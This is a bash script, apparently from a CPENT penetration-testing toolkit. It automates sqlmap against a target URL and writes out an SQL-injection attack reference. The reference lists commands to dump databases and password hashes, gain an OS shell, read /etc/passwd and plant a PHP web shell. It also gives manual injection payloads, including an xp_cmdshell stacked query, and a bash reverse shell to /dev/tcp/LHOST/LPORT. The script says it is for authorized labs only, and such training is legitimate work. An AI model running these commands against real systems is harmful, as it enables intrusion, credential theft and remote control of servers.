#!/usr/bin/env bash

# ============================================================
# CPENT Toolkit - SQLi Helper (SQLMap Automation)
#
# Usage:
#   ./sqli_helper.sh <TARGET_URL> <OUTPUT_DIR>
#
# Runs SQLMap with common options and provides manual reference.
# Authorized lab/assessment environments only.
# ============================================================

set -u
set -o pipefail

URL="${1:-}"
OUT="${2:-}"

if [[ -z "$URL" || -z "$OUT" ]]; then
    echo "Usage: $0 <TARGET_URL_WITH_PARAM> <OUTPUT_DIR>"
    echo "  Example: $0 'http://10.10.10.10/page?id=1' ./sqli_output"
    exit 1
fi

mkdir -p "$OUT"

BLUE='\033[0;34m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'
CYAN='\033[0;36m'; NC='\033[0m'
log(){ echo -e "${BLUE}[*]${NC} $1"; }
ok(){  echo -e "${GREEN}[+]${NC} $1"; }
warn(){ echo -e "${YELLOW}[!]${NC} $1"; }

echo -e "${CYAN}"
echo "============================================================"
echo "              SQL INJECTION HELPER"
echo "============================================================"
echo -e "${NC}"

if command -v sqlmap >/dev/null 2>&1; then
    log "Testing for SQL injection..."
    sqlmap -u "$URL" --batch --level=3 --risk=2 \
        --output-dir="$OUT/sqlmap" 2>&1 | tee "$OUT/sqlmap_initial.txt" || true
    ok "Initial SQLMap scan saved."

    log "Enumerating databases..."
    sqlmap -u "$URL" --batch --dbs \
        --output-dir="$OUT/sqlmap" 2>&1 | tee "$OUT/sqlmap_dbs.txt" || true
    ok "Database enumeration saved."
else
    warn "sqlmap not installed."
fi

# Attack reference
{
    echo "============================================================"
    echo "           SQL INJECTION ATTACK REFERENCE"
    echo "============================================================"
    echo "Target: $URL"
    echo "Date: $(date)"
    echo
    echo "=== DETECTION ==="
    echo "  sqlmap -u '$URL' --batch"
    echo "  sqlmap -u '$URL' --batch --level=5 --risk=3"
    echo
    echo "=== ENUMERATION ==="
    echo "  sqlmap -u '$URL' --batch --dbs                    # list databases"
    echo "  sqlmap -u '$URL' --batch -D <db> --tables         # list tables"
    echo "  sqlmap -u '$URL' --batch -D <db> -T <table> --dump  # dump table"
    echo "  sqlmap -u '$URL' --batch --passwords              # dump password hashes"
    echo "  sqlmap -u '$URL' --batch --current-user           # current DB user"
    echo "  sqlmap -u '$URL' --batch --is-dba                 # check DBA privs"
    echo
    echo "=== RCE ==="
    echo "  sqlmap -u '$URL' --batch --os-shell               # interactive OS shell"
    echo "  sqlmap -u '$URL' --batch --os-cmd='id'            # single command"
    echo
    echo "=== FILE OPERATIONS ==="
    echo "  sqlmap -u '$URL' --batch --file-read=/etc/passwd"
    echo "  sqlmap -u '$URL' --batch --file-write=shell.php --file-dest=/var/www/html/shell.php"
    echo
    echo "=== POST DATA ==="
    echo "  sqlmap -u '$URL' --data='user=admin&pass=test' --batch"
    echo
    echo "=== COOKIE / HEADER INJECTION ==="
    echo "  sqlmap -u '$URL' --cookie='session=abc123' --batch"
    echo "  sqlmap -u '$URL' --headers='X-Custom: test*' --batch"
    echo
    echo "=== THROUGH PROXY (over pivot) ==="
    echo "  sqlmap -u '$URL' --batch --proxy='socks5://127.0.0.1:1080'"
    echo
    echo "=== MANUAL SQLi PAYLOADS ==="
    echo "  Union-based:   ' UNION SELECT 1,2,3-- -"
    echo "  Error-based:   ' AND 1=CONVERT(int,@@version)-- -"
    echo "  Boolean blind: ' AND 1=1-- -  vs  ' AND 1=2-- -"
    echo "  Time blind:    ' AND SLEEP(5)-- -"
    echo "  Stacked:       '; EXEC xp_cmdshell 'whoami'-- -"
    echo
    echo "=== AFTER --OS-SHELL — PIVOT ==="
    echo "  ip a             # check second NIC"
    echo "  upgrade shell:   bash -i >& /dev/tcp/LHOST/LPORT 0>&1"
    echo "============================================================"
} > "$OUT/SQLI_ATTACK_REFERENCE.txt"

ok "SQLi attack reference saved."
ok "Results: $OUT"
